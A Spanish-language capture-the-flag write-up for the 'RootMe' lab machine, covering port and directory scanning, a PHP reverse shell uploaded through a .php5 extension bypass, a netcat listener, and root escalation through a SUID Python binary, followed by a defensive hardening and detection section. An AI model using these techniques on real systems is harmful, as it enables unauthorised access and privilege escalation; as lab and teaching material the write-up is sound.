# RootMe

Conceptos clave: File Upload Bypass, GTFOBins, Gobuster, Netcat, Port scanning, Reconnaissance, Reverse shell, SUID Privilege Escalation, SUID enumeration, TTY stabilization, Web enumeration
Dificultad: Fácil
Fecha: 5 de junio de 2026

## 1. Reconocimiento (Recon)

### Escaneo de puertos y servicios

- **Nmap (full TCP scan + detección básica):**

```bash
nmap -p- --open -T5 -v -n <IP_MAQUINA>
```

### Enumeración web

- **Gobuster (fuzzing de directorios):**

```bash
gobuster dir -u <URL> -w <DICCIONARIO>
```

## 2. Acceso Inicial (Initial Access)

### Vector de ataque

- **Vulnerabilidad:** *Unrestricted File Upload* con validación/filtrado insuficiente de extensiones.

### Explotación

1. Se identifica el panel de subida (p. ej. `/panel`) y la ruta de exposición de ficheros (p. ej. `/uploads`).
2. Se prepara una *reverse shell* en PHP, ajustando **IP** (interfaz `tun0`) y **puerto**.
3. La extensión `.php` es rechazada, por lo que se realiza *bypass* utilizando una variante permitida (p. ej. `.php5`).
4. Una vez subido el fichero, se ejecuta accediendo a la URL del recurso en `/uploads`, obteniendo sesión inversa en el listener.

### Recepción de la shell

- **Listener con Netcat:**

```bash
sudo nc -nlvp 4444
```

### Estabilización de TTY

- **Spawn de pseudo-TTY (Python):**

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

- **Ajuste de la terminal local (job control + raw mode):**

```bash
# En la shell remota
Ctrl+Z

# En tu terminal local
stty raw -echo
fg

# De vuelta en la shell remota
export TERM=xterm
stty rows <FILAS> cols <COLUMNAS>
```

## 3. Escalada de Privilegios (Privilege Escalation)

### Enumeración

- **Búsqueda de binarios SUID:**

```bash
find / -perm -u=s -type f 2>/dev/null
```

### Explotación

- Se localiza un binario SUID explotable y se eleva a `root` siguiendo una técnica compatible (referencia práctica: **GTFOBins**).
- **Escalada vía Python (ejecución con flag `-p`):**

```bash
python -c 'import os; os.execl("/bin/sh", "sh", "-p")'
```

> *Nota:* GTFOBins ([https://gtfobins.github.io/](https://gtfobins.github.io/)) es una referencia excelente para identificar vectores de escalada mediante binarios con permisos especiales.
> 

## 4. Banderas (Flags)

- **user.txt:** `/var/www/user.txt`
- **root.txt:** `/root/root.txt`
---

## 5. Blue Team — Defensa y Hardening

### 5.1 Subida de ficheros sin restricción (File Upload)
* **Remediación:** validar la extensión contra una *allowlist* estricta (no una *blocklist*: `.php5`, `.phtml`, `.phar`, etc. evaden los filtros ingenuos), verificar el *Content-Type* y los *magic bytes* reales, y renombrar el fichero con un identificador aleatorio. Servir el directorio de subidas desde almacenamiento sin ejecución de código (`php_admin_flag engine off` o un bucket externo) para que un script subido nunca se interprete.
* **Detección:** alertar en el WAF/logs de Apache sobre peticiones `POST` al panel de subida seguidas de `GET` a `/uploads/*.php*`. La aparición de un nuevo fichero ejecutable en el directorio de uploads es un IoC claro (vigilar con `auditd`/`inotify`).

### 5.2 Reverse shell saliente
* **Remediación:** aplicar *egress filtering* en el firewall; un servidor web rara vez necesita iniciar conexiones salientes a puertos arbitrarios. Bloquear tráfico de salida no esperado corta la *reverse shell*.
* **Detección:** monitorizar conexiones salientes del usuario `www-data` hacia IPs externas en puertos altos.

### 5.3 Escalada por binario SUID (Python)
* **Remediación:** eliminar el bit SUID de binarios que permiten *shell escape* (`chmod -s`). Un intérprete como Python nunca debe ser SUID. Auditar periódicamente: `find / -perm -4000 -type f 2>/dev/null` y contrastar con GTFOBins.
* **Detección:** `auditd` sobre `execve` de binarios SUID que generen un proceso hijo `/bin/sh` con UID efectivo 0.

*Escrito por Juan Merino Garrido – Estudiante de Ingeniería Informática*
